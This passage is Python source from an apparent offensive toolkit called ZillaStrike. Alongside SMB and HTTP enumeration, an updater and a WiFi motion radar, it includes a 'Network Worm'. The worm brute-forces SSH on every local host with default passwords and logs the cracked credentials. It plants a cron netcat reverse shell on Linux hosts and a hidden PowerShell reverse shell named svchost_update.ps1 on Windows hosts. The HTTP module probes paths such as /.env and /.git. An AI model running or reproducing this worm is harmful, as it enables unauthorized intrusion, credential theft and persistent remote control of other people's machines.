        ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
        outpath = f"{nh_loot}/nethunter_smb_{ts}.txt"

        plog("red", "\n[Network Hunter] SMB Enumeration")
        print()

        with open(outpath, 'w') as out:
            log_both("=== SMB Enumeration ===", "red", out)
            targets = get_targets_by_port("445")
            if not targets:
                log_both("[*] No SMB targets found", "yellow", out)
            else:
                for ip in targets:
                    log_both(f"\n  [{ip}]", "green", out)
                    log_both(f"    ✓ SMB on port 445", "green", out)
                    log_both(f"    Next Steps:", "yellow", out)
                    log_both(f"      smbclient -L //{ip} -U '' -N", "blue", out)
                    log_both(f"      smbmap -H {ip}", "blue", out)
                    log_both(f"      enum4linux -a {ip}", "blue", out)
                    log_both(f"      crackmapexec smb {ip}", "blue", out)

            log_both(f"\n[+] Saved: {outpath}", "green", out)

        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── Sub-action: HTTP Enum ──
    def nh_http(stdscr):
        if not os.path.exists(scan_file):
            show_msg(stdscr, "Run Network Scan first!", 7)
            return
        curses.endwin()

        ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
        outpath = f"{nh_loot}/nethunter_http_{ts}.txt"

        plog("red", "\n[Network Hunter] HTTP Enumeration")
        print()

        http_ports = [80, 1337, 8080, 8000, 8888, 3000, 5000, 9000, 8443, 443, 8081, 8082, 8090]
        default_paths = [
            "/admin", "/login", "/api", "/admin/login", "/wp-admin",
            "/administrator", "/phpmyadmin", "/console", "/panel",
            "/control", "/dashboard", "/.git", "/.env", "/config.php",
            "/web.config", "/robots.txt", "/backup", "/uploads",
            "/download", "/test", "/dev", "/debug",
        ]

        with open(outpath, 'w') as out:
            log_both("=== HTTP Enumeration ===", "red", out)

            for port in http_ports:
                targets = get_targets_by_port(str(port))
                if not targets:
                    continue

                log_both(f"\n  HTTP Targets (Port {port}):", "yellow", out)

                for ip in targets:
                    log_both(f"\n    [{ip}:{port}]", "green", out)
                    log_both(f"      ✓ HTTP on port {port}", "green", out)
                    log_both(f"      Checking common paths...", "blue", out)

                    found_paths = 0
                    for path in default_paths:
                        try:
                            r = subprocess.run(
                                ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                                 "--max-time", "2", f"http://{ip}:{port}{path}"],
                                capture_output=True, text=True, timeout=5)
                            code = r.stdout.strip()
                            if code and code != "404" and code != "000":
                                log_both(f"        {path} (HTTP {code})", "green", out)
                                found_paths += 1
                        except:
                            continue

                    if found_paths == 0:
                        log_both(f"        No common paths found", "yellow", out)

                    log_both(f"      Next Steps:", "yellow", out)
                    log_both(f"        ffuf -w wordlist.txt -u http://{ip}:{port}/FUZZ", "blue", out)
                    log_both(f"        whatweb http://{ip}:{port}", "blue", out)

            log_both(f"\n[+] Saved: {outpath}", "green", out)

        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── Sub-action: Run All ──
    def nh_all(stdscr):
        if not os.path.exists(scan_file):
            show_msg(stdscr, "Run Network Scan first!", 7)
            return
        curses.endwin()
        plog("red", "\n[Network Hunter] Running All Sprays...")
        print()
        # Return to curses briefly for each sub-action
        stdscr.refresh(); curses.doupdate()
        nh_ftp(stdscr)
        nh_ssh(stdscr)
        nh_smb(stdscr)
        nh_http(stdscr)

    # ── Main sub-menu loop ──
    while True:
        action = pick_list(stdscr, "Network Hunter", [
            ("Network Scan (Run First)", "scan"),
            ("FTP Spray", "ftp"),
            ("SSH Recon", "ssh"),
            ("SMB Enum", "smb"),
            ("HTTP Enum", "http"),
            ("Run All Sprays", "all"),
        ])
        if not action:
            return
        if action == "scan":    nh_scan(stdscr)
        elif action == "ftp":   nh_ftp(stdscr)
        elif action == "ssh":   nh_ssh(stdscr)
        elif action == "smb":   nh_smb(stdscr)
        elif action == "http":  nh_http(stdscr)
        elif action == "all":   nh_all(stdscr)

# ── SMB Spy ───────────────────────────────────────────
def smbspy_menu(stdscr):
    """SMB Spy — discover SMB hosts on the network.
    Ported from Hackazillarex's WiFi Pineapple Pager payload."""

    # ── Interface Selection ──
    iface_choice = pick_list(stdscr, "SMB Spy - Interface", [
        ("wlan0 (WiFi)", "wlan0"),
        ("eth0 (Ethernet)", "eth0"),
    ])
    if not iface_choice:
        return
    iface = iface_choice

    curses.endwin()

    ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
    loot_dir = f"{LOOT_DIR}/misc"
    os.makedirs(loot_dir, exist_ok=True)
    outfile = f"{loot_dir}/smb_hosts_{ts}.txt"
    rawfile = f"{loot_dir}/smb_nmap_raw_{ts}.txt"

    def plog(color, msg):
        colors = {"red": "31", "green": "32", "blue": "34", "yellow": "33"}
        c = colors.get(color, "37")
        print(f"\033[1;{c}m{msg}\033[0m")
        sys.stdout.flush()

    def log_both(msg, color="blue"):
        plog(color, msg)
        with open(outfile, 'a') as f:
            f.write(msg + "\n")

    plog("red", "")
    plog("red", "  ╔═══════════════════════════════╗")
    plog("red", "  ║   SMB Spy v1.0                ║")
    plog("red", "  ║   by Hackazillarex            ║")
    plog("red", "  ╚═══════════════════════════════╝")
    print()

    # ── Handle eth0 ──
    if iface == "eth0":
        if not os.path.exists(f"/sys/class/net/{iface}"):
            plog("red", f"[!] {iface} not present — no Ethernet adapter detected")
            print("\nPress any key...")
            wait_key()
            return
        plog("blue", f"[*] Bringing {iface} up...")
        subprocess.run(f"sudo ip link set {iface} up", shell=True, timeout=5)
        plog("blue", f"[*] Requesting DHCP lease on {iface}...")
        r = subprocess.run(f"sudo dhclient {iface} 2>/dev/null || sudo udhcpc -i {iface} -q 2>/dev/null",
                          shell=True, timeout=15)
        time.sleep(2)

    # ── Detect CIDR ──
    log_both(f"[*] Using interface: {iface}")

    try:
        net_r = subprocess.run(f"ip -4 route show dev {iface} | awk '/scope link/ {{print $1}}'",
                              shell=True, capture_output=True, text=True, timeout=5)
        cidr = net_r.stdout.strip()
    except:
        cidr = ""

    if not cidr:
        # Fallback: derive from ip addr
        try:
            ip_r = subprocess.run(f"ip -4 addr show {iface} | grep inet | awk '{{print $2}}'",
                                 shell=True, capture_output=True, text=True, timeout=5)
            cidr = ip_r.stdout.strip().split('\n')[0]
        except:
            pass

    if not cidr:
        plog("red", f"[!] Failed to obtain network on {iface}")
        print("\nPress any key...")
        wait_key()
        return

    log_both(f"[+] Detected network: {cidr}", "green")
    log_both("────────────────────────────────")
    log_both("[*] Starting SMB discovery scan (port 445)...")
    print()

    # ── Nmap SMB scan ──
    try:
        r = subprocess.run(f"nmap -p 445 -n {cidr}",
                          shell=True, capture_output=True, text=True, timeout=120)
        raw_output = r.stdout
        with open(rawfile, 'w') as f:
            f.write(raw_output)
    except subprocess.TimeoutExpired:
        plog("yellow", "[!] Nmap scan timed out")
        raw_output = ""
    except Exception as e:
        plog("red", f"[!] Scan error: {e}")
        raw_output = ""

    # ── Parse results ──
    current_ip = ""
    found_flag = False
    smb_hosts = []

    for line in raw_output.split('\n'):
        if 'Nmap scan report for' in line:
            current_ip = line.split()[-1]
            found_flag = False

        if '445/tcp open' in line:
            log_both(f"", "green")
            log_both(f"  SMB OPEN: {current_ip}", "green")
            smb_hosts.append(current_ip)
            found_flag = True

        if 'MAC Address' in line and found_flag:
            parts = line.split()
            mac = parts[2] if len(parts) >= 3 else "unknown"
            vendor = ""
            if '(' in line and ')' in line:
                vendor = line.split('(')[1].split(')')[0]
            log_both(f"    MAC: {mac}")
            log_both(f"    Vendor: {vendor}")
            found_flag = False

    # ── Next-step suggestions ──
    print()
    log_both("════════════════════════════════")
    log_both("NEXT STEP SUGGESTIONS", "yellow")
    log_both("════════════════════════════════")

    if not smb_hosts:
        log_both("[*] No SMB hosts found", "yellow")
    else:
        for ip in smb_hosts:
            log_both(f"")
            log_both(f"  Target: {ip}", "green")
            log_both(f"    smbclient -L //{ip} -U user")
            log_both(f"    smbmap -H {ip} -u user -p pass")
            log_both(f"    crackmapexec smb {ip}")

    # ── Summary ──
    print()
    log_both("════════════════════════════════")
    log_both(f"[+] Found {len(smb_hosts)} SMB host(s)", "green")
    log_both(f"[+] Loot: {outfile}")
    log_both(f"[+] Raw:  {rawfile}")

    print("\nPress any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()

# ── Network Worm ──────────────────────────────────────
def networm_menu(stdscr):
    """Network Worm — SSH brute force + reverse shell deployment.
    Ported from Hackazillarex's WiFi Pineapple Pager payload."""
    global HISTORY

    # ── Warning ──
    if not confirm(stdscr, "Launch Network Worm?"):
        return

    # ── Interface Selection ──
    iface_choice = pick_list(stdscr, "Network Worm - Interface", [
        ("wlan0 (WiFi)", "wlan0"),
        ("eth0 (Ethernet)", "eth0"),
    ])
    if not iface_choice:
        return
    iface = iface_choice

    # ── Listener IP ──
    listener_ip = get_input(stdscr, "Listener IP", default="10.0.0.222")
    if not listener_ip:
        return

    # ── Listener Port ──
    listener_port = get_input(stdscr, "Listener Port", default="4444")
    if not listener_port:
        return

    # ── Credential list (editable) ──
    default_creds = [
        "root:root", "root:password", "root:12345", "root:toor",
        "admin:admin", "admin:password", "admin:12345",
        "test:test", "oracle:oracle", "postgres:postgres",
        "pi:raspberry", "pi:pi",
    ]
    cred_choice = pick_list(stdscr, "Credentials", [
        (f"Default list ({len(default_creds)} creds)", "default"),
        ("Add user:pass to defaults", "add"),
        ("Custom creds only", "custom"),
    ])
    if not cred_choice:
        return

    if cred_choice == "add":
        new_cred = get_input(stdscr, "user:pass")
        if new_cred and ":" in new_cred:
            default_creds.append(new_cred.strip())
            show_msg(stdscr, f"Added! Now {len(default_creds)} creds", 3)
        elif new_cred:
            show_msg(stdscr, "Format: user:pass", 7)
            return
        else:
            return
        credentials = default_creds
    elif cred_choice == "custom":
        cred_str = get_input(stdscr, "user:pass (space-sep)")
        if not cred_str:
            return
        credentials = cred_str.split()
    else:
        credentials = default_creds

    # ── Drop to raw terminal for output ──
    curses.endwin()

    ts = datetime.datetime.now().strftime("%Y-%m-%d_%H%M%S")
    loot_dir = f"{LOOT_DIR}/misc"
    os.makedirs(loot_dir, exist_ok=True)
    loot_file = f"{loot_dir}/worm_{ts}.txt"
    compromised_log = f"{loot_dir}/worm_compromised.log"
    cleanup_file = f"{loot_dir}/worm_cleanup_{ts}.txt"

    def plog(color, msg):
        colors = {"red": "31", "green": "32", "blue": "34", "yellow": "33"}
        c = colors.get(color, "37")
        print(f"\033[1;{c}m{msg}\033[0m")
        sys.stdout.flush()

    plog("red", "")
    plog("red", "  ╔═══════════════════════════════╗")
    plog("red", "  ║   Network Worm v1.0           ║")
    plog("red", "  ║   by Hackazillarex            ║")
    plog("red", "  ╚═══════════════════════════════╝")
    plog("blue", f"  Interface : {iface}")
    plog("blue", f"  Listener  : {listener_ip}:{listener_port}")
    print()

    # ── Check sshpass dependency ──
    try:
        subprocess.run(["which", "sshpass"], capture_output=True, check=True)
    except (subprocess.CalledProcessError, FileNotFoundError):
        plog("yellow", "[*] sshpass not found — installing...")
        r = subprocess.run("sudo apt install -y sshpass 2>&1", shell=True,
                          capture_output=True, text=True, timeout=60)
        try:
            subprocess.run(["which", "sshpass"], capture_output=True, check=True)
            plog("green", "[+] sshpass installed")
        except:
            plog("red", "[!] Failed to install sshpass — aborting")
            print("\nPress any key...")
            wait_key()
            return

    # ── Detect network ──
    plog("blue", f"[*] Detecting network on {iface}...")

    try:
        gw_r = subprocess.run(f"ip route show dev {iface} | awk '/default/ {{print $3}}'",
                             shell=True, capture_output=True, text=True, timeout=5)
        gateway = gw_r.stdout.strip()
        net_r = subprocess.run(f"ip -4 route show dev {iface} | awk '/scope link/ {{print $1}}'",
                              shell=True, capture_output=True, text=True, timeout=5)
        subnet = net_r.stdout.strip()
    except:
        gateway = ""
        subnet = ""

    if not gateway or not subnet:
        # Fallback: try to get subnet from ip addr
        try:
            ip_r = subprocess.run(f"ip -4 addr show {iface} | grep inet | awk '{{print $2}}'",
                                 shell=True, capture_output=True, text=True, timeout=5)
            cidr = ip_r.stdout.strip().split('\n')[0]
            if cidr:
                subnet = cidr
                # Derive gateway as .1
                parts = cidr.split('/')[0].split('.')
                parts[3] = '1'
                gateway = '.'.join(parts)
        except:
            pass

    if not subnet:
        plog("red", f"[!] Could not detect network on {iface}")
        print("\nPress any key...")
        wait_key()
        return

    plog("green", f"  Gateway: {gateway}")
    plog("green", f"  Subnet : {subnet}")

    # ── Write loot header ──
    with open(loot_file, 'w') as f:
        f.write(f"Network Worm v1.0 - ZillaStrike\n")
        f.write(f"By Hackazillarex\n")
        f.write(f"{'='*40}\n")
        f.write(f"Timestamp  : {ts}\n")
        f.write(f"Interface  : {iface}\n")
        f.write(f"Gateway    : {gateway}\n")
        f.write(f"Subnet     : {subnet}\n")
        f.write(f"Listener   : {listener_ip}:{listener_port}\n\n")
        f.write(f"--- Scan Results ---\n")

    # ── Host discovery ──
    plog("blue", "[*] Scanning for live hosts (nmap ping sweep)...")
    try:
        r = subprocess.run(f"nmap -sn -PR -n -e {iface} {subnet}",
                          shell=True, capture_output=True, text=True, timeout=120)
        hosts = [line.split()[-1] for line in r.stdout.split('\n')
                 if 'Nmap scan report for' in line]
    except subprocess.TimeoutExpired:
        plog("yellow", "[!] Nmap scan timed out")
        hosts = []
    except Exception as e:
        plog("red", f"[!] Scan error: {e}")
        hosts = []

    # Remove our own IP and gateway from targets
    try:
        my_ip_r = subprocess.run(f"ip -4 addr show {iface} | grep inet | awk '{{print $2}}' | cut -d/ -f1",
                                shell=True, capture_output=True, text=True, timeout=5)
        my_ip = my_ip_r.stdout.strip()
        hosts = [h for h in hosts if h != my_ip and h != gateway]
    except:
        pass

    plog("green", f"[+] Found {len(hosts)} host(s)")
    with open(loot_file, 'a') as f:
        f.write(f"Live Hosts: {len(hosts)}\n\n")
        f.write(f"--- Brute Force Results ---\n")

    if not hosts:
        plog("yellow", "[*] No hosts to attack")
        with open(loot_file, 'a') as f:
            f.write("No live hosts found\n")
        print("\nPress any key...")
        wait_key()
        return

    # ── SSH Brute Force + Payload Deployment ──
    plog("blue", "[*] Starting SSH brute force...")
    compromised = 0
    cleanup_cmds = []

    for target_ip in hosts:
        plog("blue", f"  Trying: {target_ip}")

        for cred in credentials:
            if ':' not in cred:
                continue
            ssh_user = cred.split(':')[0]
            ssh_pass = cred.split(':',1)[1]

            try:
                r = subprocess.run(
                    ["sshpass", "-p", ssh_pass, "ssh",
                     "-o", "StrictHostKeyChecking=no",
                     "-o", "ConnectTimeout=3",
                     "-o", "BatchMode=no",
                     f"{ssh_user}@{target_ip}", "echo ok"],
                    capture_output=True, text=True, timeout=10)

                if r.returncode != 0:
                    continue

                # ── Got access — detect OS ──
                os_r = subprocess.run(
                    ["sshpass", "-p", ssh_pass, "ssh",
                     "-o", "StrictHostKeyChecking=no",
                     "-o", "ConnectTimeout=3",
                     f"{ssh_user}@{target_ip}",
                     "uname -s 2>/dev/null"],
                    capture_output=True, text=True, timeout=10)
                detected_os = os_r.stdout.strip()

                if not detected_os:
                    detected_os = "Windows"

                plog("green", f"  [COMPROMISED] {target_ip} ({ssh_user}:{ssh_pass}) [{detected_os}]")

                entry = f"[{ts}] HOST: {target_ip} | USER: {ssh_user} | PASS: {ssh_pass} | OS: {detected_os}"
                with open(compromised_log, 'a') as f:
                    f.write(entry + "\n")
                with open(loot_file, 'a') as f:
                    f.write(entry + "\n")

                if detected_os == "Linux":
                    # ── Linux: cron + netcat reverse shell ──
                    cron_job = f"* * * * * /bin/nc {listener_ip} {listener_port} -e /bin/sh"
                    subprocess.run(
                        ["sshpass", "-p", ssh_pass, "ssh",
                         "-o", "StrictHostKeyChecking=no",
                         "-o", "ConnectTimeout=3",
                         f"{ssh_user}@{target_ip}",
                         f"(crontab -l 2>/dev/null | grep -v 'nc {listener_ip}'; echo '{cron_job}') | crontab -"],
                        capture_output=True, timeout=15)

                    plog("green", f"    Cron deployed -> {target_ip}")
                    with open(loot_file, 'a') as f:
                        f.write(f"  [+] Linux: cron reverse shell deployed\n")
                    cleanup_cmds.append(
                        f"sshpass -p {ssh_pass} ssh -o StrictHostKeyChecking=no "
                        f"{ssh_user}@{target_ip} "
                        f"\"crontab -l | grep -v 'nc {listener_ip}' | crontab -\"")

                elif detected_os == "Windows":
                    # ── Windows: PowerShell reverse shell via SSH ──
                    ps_script = (
                        f"while($true){{try{{$c=New-Object Net.Sockets.TCPClient("
                        f"'{listener_ip}',{listener_port});$s=$c.GetStream();"
                        f"[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))"
                        f" -ne 0){{$d=(New-Object System.Text.ASCIIEncoding).GetString("
                        f"$b,0,$i);$r=(iex $d 2>&1|Out-String);$rb=([text.encoding]::"
                        f"ASCII).GetBytes($r+'PS> ');$s.Write($rb,0,$rb.Length)}};"
                        f"$c.Close()}}catch{{}};Start-Sleep 30}}")
                    ps_local = f"/tmp/win_shell_{target_ip}.ps1"
                    ps_remote = "/Windows/Temp/svchost_update.ps1"

                    with open(ps_local, 'w') as f:
                        f.write(ps_script)

                    # Upload PS1
                    subprocess.run(
                        ["sshpass", "-p", ssh_pass, "scp",
                         "-o", "StrictHostKeyChecking=no",
                         "-o", "ConnectTimeout=5",
                         ps_local, f"{ssh_user}@{target_ip}:{ps_remote}"],
                        capture_output=True, timeout=15)

                    # Launch backgrounded
                    subprocess.Popen(
                        ["sshpass", "-p", ssh_pass, "ssh",
                         "-o", "StrictHostKeyChecking=no",
                         "-o", "ConnectTimeout=3",
                         f"{ssh_user}@{target_ip}",
                         f"powershell -w hidden -nop -f C:\\Windows\\Temp\\svchost_update.ps1"],
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

                    plog("green", f"    PS shell launched -> {target_ip}")
                    with open(loot_file, 'a') as f:
                        f.write(f"  [+] Windows: PS reverse shell launched\n")
                    cleanup_cmds.append(
                        f"sshpass -p {ssh_pass} ssh -o StrictHostKeyChecking=no "
                        f"{ssh_user}@{target_ip} "
                        f"\"powershell -c 'Get-Process powershell | Stop-Process -Force'\"")
                    cleanup_cmds.append(
                        f"sshpass -p {ssh_pass} ssh -o StrictHostKeyChecking=no "
                        f"{ssh_user}@{target_ip} "
                        f"\"del C:\\Windows\\Temp\\svchost_update.ps1\"")
                else:
                    plog("yellow", f"    Unknown OS on {target_ip} — skipped")
                    with open(loot_file, 'a') as f:
                        f.write(f"  [-] Payload skipped (OS: {detected_os})\n")

                compromised += 1
                break  # Got in, move to next host

            except subprocess.TimeoutExpired:
                continue
            except Exception:
                continue

    # ── Write cleanup commands ──
    with open(loot_file, 'a') as f:
        f.write(f"\n=== Cleanup Commands ===\n")
        if cleanup_cmds:
            for cmd in cleanup_cmds:
                f.write(cmd + "\n")
            with open(cleanup_file, 'w') as cf:
                for cmd in cleanup_cmds:
                    cf.write(cmd + "\n")
        else:
            f.write("No cleanup needed\n")

        f.write(f"\n=== Summary ===\n")
        f.write(f"Compromised : {compromised} host(s)\n")
        f.write(f"Listener    : {listener_ip}:{listener_port}\n")
        f.write(f"Loot        : {loot_file}\n")
        if cleanup_cmds:
            f.write(f"Cleanup     : {cleanup_file}\n")

    # ── Summary ──
    print()
    plog("red", "═══════════════════════════════")
    plog("green", f"  Compromised: {compromised} host(s)")
    plog("blue", f"  Loot: {loot_file}")
    if cleanup_cmds:
        plog("yellow", f"  Cleanup: {cleanup_file}")
    plog("red", "═══════════════════════════════")

    print("\nPress any key...")
    wait_key()
    stdscr.refresh(); curses.doupdate()


# ── OTA Updater ───────────────────────────────────────
def _ota_curl(url, output=None, timeout=15):
    try:
        if output:
            r = subprocess.run(["curl","-fsSL","--connect-timeout",str(timeout),"-o",output,url],
                               capture_output=True, text=True, timeout=timeout+10)
            return r.returncode == 0
        else:
            r = subprocess.run(["curl","-fsSL","--connect-timeout",str(timeout),url],
                               capture_output=True, text=True, timeout=timeout+10)
            return r.stdout if r.returncode == 0 else None
    except: return None

def ota_check():
    raw = _ota_curl(OTA_VERSION_URL)
    if not raw: return None
    try: info = json.loads(raw)
    except: return None
    remote_zs = info.get("zillastrike_version","0.0.0")
    remote_fw = info.get("dongle_fw_version","0.0.0")
    changelog = info.get("changelog","")
    def _ver_tuple(v):
        try: return tuple(int(x) for x in v.split("."))
        except: return (0,0,0)
    zs_update = _ver_tuple(remote_zs) > _ver_tuple(VERSION)
    local_fw = "0.0.0"
    vf = DONGLE_FW_PATH + ".version"
    if os.path.exists(vf):
        try:
            with open(vf) as f: local_fw = f.read().strip()
        except: pass
    fw_update = _ver_tuple(remote_fw) > _ver_tuple(local_fw)
    return {"zs_avail":zs_update, "zs_remote":remote_zs, "fw_avail":fw_update,
            "fw_remote":remote_fw, "fw_local":local_fw, "changelog":changelog}

def ota_apply_zs(stdscr):
    stdscr.clear(); stdscr.addstr(1,2,"⚡ OTA Update", curses.A_BOLD)
    stdscr.addstr(3,2,"Downloading ZillaStrike..."); stdscr.refresh()
    tmp = tempfile.mktemp(suffix=".py")
    if not _ota_curl(OTA_ZS_URL, tmp, 30):
        show_msg(stdscr, "Download failed!", 6); return False
    try:
        with open(tmp) as f: c = f.read()
        if "ZillaStrike" not in c: raise ValueError
    except:
        show_msg(stdscr, "Invalid file!", 6); os.remove(tmp); return False
    bak = ZILLASTRIKE_PATH + ".bak"
    try: shutil.copy2(ZILLASTRIKE_PATH, bak)
    except: pass
    try:
        shutil.copy2(tmp, ZILLASTRIKE_PATH)
        os.chmod(ZILLASTRIKE_PATH, 0o755)
        os.remove(tmp)
    except Exception as e:
        if os.path.exists(bak): shutil.copy2(bak, ZILLASTRIKE_PATH)
        show_msg(stdscr, f"Install failed: {e}", 6); return False
    stdscr.addstr(5,2,"✓ Installed! Restarting..."); stdscr.refresh()
    curses.napms(1500)
    subprocess.run(["systemctl","restart","zillastrike"], capture_output=True, timeout=10)
    return True

def ota_apply_fw(stdscr):
    stdscr.clear(); stdscr.addstr(1,2,"⚡ Dongle Firmware Update", curses.A_BOLD)
    stdscr.addstr(3,2,"Downloading firmware..."); stdscr.refresh()
    os.makedirs(os.path.dirname(DONGLE_FW_PATH), exist_ok=True)
    tmp = tempfile.mktemp(suffix=".bin")
    if not _ota_curl(OTA_FW_URL, tmp, 60):
        show_msg(stdscr, "Download failed!", 6); return False
    try:
        with open(tmp,"rb") as f: magic = f.read(1)
        if magic != b"\xe9": raise ValueError
    except:
        show_msg(stdscr, "Invalid firmware!", 6); os.remove(tmp); return False
    shutil.move(tmp, DONGLE_FW_PATH)
    info = ota_check()
    if info:
        with open(DONGLE_FW_PATH+".version","w") as f: f.write(info["fw_remote"])
    show_msg(stdscr, "✓ Firmware downloaded!", 6)
    return True

def ota_menu(stdscr):
    stdscr.clear(); stdscr.addstr(1,2,"⚡ Check for Updates", curses.A_BOLD)
    stdscr.addstr(3,2,"Checking..."); stdscr.refresh()
    info = ota_check()
    if info is None:
        show_msg(stdscr, "Cannot reach update server", 6); return
    stdscr.clear(); stdscr.addstr(1,2,"⚡ ZillaOS Updates", curses.A_BOLD)
    row = 3
    if info["zs_avail"]:
        stdscr.addstr(row,2,f"ZillaStrike: v{VERSION} -> v{info['zs_remote']}")
        row += 1; stdscr.addstr(row,4,"UPDATE AVAILABLE", curses.A_BOLD)
    else:
        stdscr.addstr(row,2,f"ZillaStrike: v{VERSION} (latest)")
    row += 2
    if info["fw_avail"]:
        stdscr.addstr(row,2,f"Radar FW: v{info['fw_local']} -> v{info['fw_remote']}")
        row += 1; stdscr.addstr(row,4,"FIRMWARE UPDATE AVAILABLE", curses.A_BOLD)
    else:
        fw_str = "Not installed" if info["fw_local"]=="0.0.0" else f"v{info['fw_local']} (latest)"
        stdscr.addstr(row,2,f"Radar FW: {fw_str}")
    row += 2
    if info["changelog"]:
        stdscr.addstr(row,2,"What's new:"); row += 1
        for cl in info["changelog"].split("\n")[:4]:
            stdscr.addstr(row,4,cl[:60]); row += 1
        row += 1
    opts = []
    if info["zs_avail"]: opts.append(("Update ZillaStrike","zs"))
    if info["fw_avail"]: opts.append(("Update Radar FW","fw"))
    if info["zs_avail"] and info["fw_avail"]: opts.insert(0,("Update All","all"))
    opts.append(("Back","back"))
    sel = 0
    while True:
        for i,(label,_) in enumerate(opts):
            pf = ">>> " if i==sel else "    "
            stdscr.addstr(row+i,2,f"{pf}{label}    ", curses.A_BOLD if i==sel else 0)
        stdscr.refresh()
        k = stdscr.getch()
        if k in (ord('f'),curses.KEY_UP): sel=(sel-1)%len(opts)
        elif k in (ord('x'),curses.KEY_DOWN): sel=(sel+1)%len(opts)
        elif k in (ord('\n'),ord(' '),10,13):
            act = opts[sel][1]
            if act=="back": return
            if act in ("zs","all"): ota_apply_zs(stdscr); return
            if act=="fw":
                ota_apply_fw(stdscr)
                if act=="all" and info["zs_avail"]: ota_apply_zs(stdscr)
                return
        elif k==27: return

# ── WiFi Radar ────────────────────────────────────────
def radar_find_dongle():
    for p in ["/dev/ttyACM0","/dev/ttyACM1","/dev/ttyUSB0","/dev/ttyUSB1"]:
        if os.path.exists(p): return p
    return None

def radar_check_fw(port, timeout=1):
    try:
        import serial
        ser = serial.Serial(port, 115200, timeout=timeout)
        ser.close()
        return "stock"
    except: return None

def radar_get_wifi():
    try:
        r = subprocess.run(["nmcli","-t","-f","NAME,TYPE","con","show","--active"],
                           capture_output=True, text=True, timeout=5)
        cn = None
        for ln in r.stdout.strip().split("\n"):
            if "wireless" in ln or "wifi" in ln or "802-11" in ln:
                cn = ln.split(":")[0]; break
        if not cn: return None, None
        r2 = subprocess.run(["nmcli","-s","-g","802-11-wireless.ssid,802-11-wireless-security.psk","con","show",cn],
                            capture_output=True, text=True, timeout=5)
        pts = r2.stdout.strip().split("\n")
        return (pts[0], pts[1]) if len(pts)>=2 else (pts[0],"") if pts else (None,None)
    except: return None, None

def radar_flash(stdscr, port):
    fw_dir = DONGLE_FW_DIR
    bl = os.path.join(fw_dir, "bootloader.bin")
    pt = os.path.join(fw_dir, "partition-table.bin")
    app = os.path.join(fw_dir, "wifi_sensing_demo.bin")
    for f in [bl, pt, app]:
        if not os.path.exists(f):
            show_msg(stdscr, f"Missing: {os.path.basename(f)}", 6)
            return False
    stdscr.addstr(5,2,"Flashing... DO NOT UNPLUG!"); stdscr.refresh()
    try:
        r = subprocess.run(["esptool.py","--chip","esp32s3","-b","115200",
                            "--before","default_reset","--after","hard_reset","-p",port,
                            "write_flash","0x0",bl,"0x8000",pt,"0x10000",app],
                           capture_output=True, text=True, timeout=300)
        if r.returncode == 0:
            stdscr.addstr(7,2,"✓ Flash complete! Waiting for reboot...")
            stdscr.refresh()
            import serial as _s
            for _w in range(5):
                curses.napms(2000)
                try:
                    _ts = _s.Serial(port, 115200, timeout=1); _ts.close(); break
                except: pass
            return True
        else:
            show_msg(stdscr, "Flash failed! " + r.stderr[-80:], 6); return False
    except FileNotFoundError:
        show_msg(stdscr, "esptool.py not found! pip install esptool", 6); return False
    except subprocess.TimeoutExpired:
        show_msg(stdscr, "Flash timed out!", 6); return False

def radar_send_wifi(port, ssid, psk):
    try:
        import serial
        ser = serial.Serial(port, 115200, timeout=2); time.sleep(1)
        ser.write(f"WIFI_SET:{ssid}:{psk}\n".encode()); time.sleep(1)
        resp = ser.read(256).decode("utf-8",errors="ignore"); ser.close()
        return "OK" in resp or "CONNECTED" in resp
    except: return False

def radar_parse_csi(line):
    data = {}
    for f,t in [("motion_status","b"),("presence_ready","b"),("presence_someone","b"),
                ("jitter_value","f"),("wander_value","f"),("smooth_scaled","f"),
                ("init_stage_name","s"),("state_name","s")]:
        if t=="b":
            m = re.search(rf'"{f}"\s*:\s*(true|false)', line)
            if m: data[f] = m.group(1)=="true"
        elif t=="f":
            m = re.search(rf'"{f}"\s*:\s*([0-9.]+)', line)
            if m: data[f] = float(m.group(1))
        elif t=="s":
            m = re.search(rf'"{f}"\s*:"([^"]*)"', line)
            if m: data[f] = m.group(1)
    return data

def radar_live(stdscr, port):
    try:
        import serial
    except ImportError:
        show_msg(stdscr, "pyserial not installed! pip install pyserial", 6); return
    stdscr.clear(); h, w = stdscr.getmaxyx()
    draw_header(stdscr, w)
    stdscr.addstr(3,2,"Connecting to dongle..."); stdscr.refresh()
    try:
        ser = serial.Serial(port, 115200, timeout=1)
    except Exception as e:
        show_msg(stdscr, f"Cannot open {port}", 6); return
    curses.curs_set(0); stdscr.nodelay(True); stdscr.timeout(250)
    mj, mw = 1.0, 1.0
    hist = []; fc = 0
    try:
        while True:
            k = stdscr.getch()
            if k in (27, ord('q'), ord('z')): break
            try:
                raw = ser.readline()
                if not raw: continue
                line = raw.decode("utf-8",errors="ignore").strip()
            except: continue
            if '"peer":"AP"' not in line: continue
            idx = line.find('{')
            if idx < 0: continue
            line = line[idx:]
            if '"type":"sample"' not in line: continue
            d = radar_parse_csi(line)
            if not d: continue
            fc += 1
            if fc % 2 != 0: continue
            jit = d.get("jitter_value",0); wan = d.get("wander_value",0)
            mot = d.get("motion_status",False)
            pre = d.get("presence_someone",False)
            rdy = d.get("presence_ready",False)
            stg = d.get("init_stage_name","?")
            if jit > mj: mj = jit*1.2
            if wan > mw: mw = wan*1.2
            hist.append(1 if mot else 0)
            if len(hist) > 25: hist.pop(0)
            try:
                stdscr.erase(); h, w = stdscr.getmaxyx()
                draw_header(stdscr, w)
                if not rdy:
                    stdscr.addstr(2,1,f" CALIBRATING [{stg}]", curses.color_pair(7))
                elif mot:
                    stdscr.addstr(2,1," >>> MOTION DETECTED <<< ", curses.color_pair(2)|curses.A_BOLD)
                elif pre:
                    stdscr.addstr(2,1," PRESENCE ", curses.color_pair(7))
                else:
                    stdscr.addstr(2,1," CLEAR ", curses.color_pair(6))
                bw = min(RADAR_BAR_WIDTH, w-8)
                jf = min(int((jit/mj)*bw), bw) if mj>0 else 0
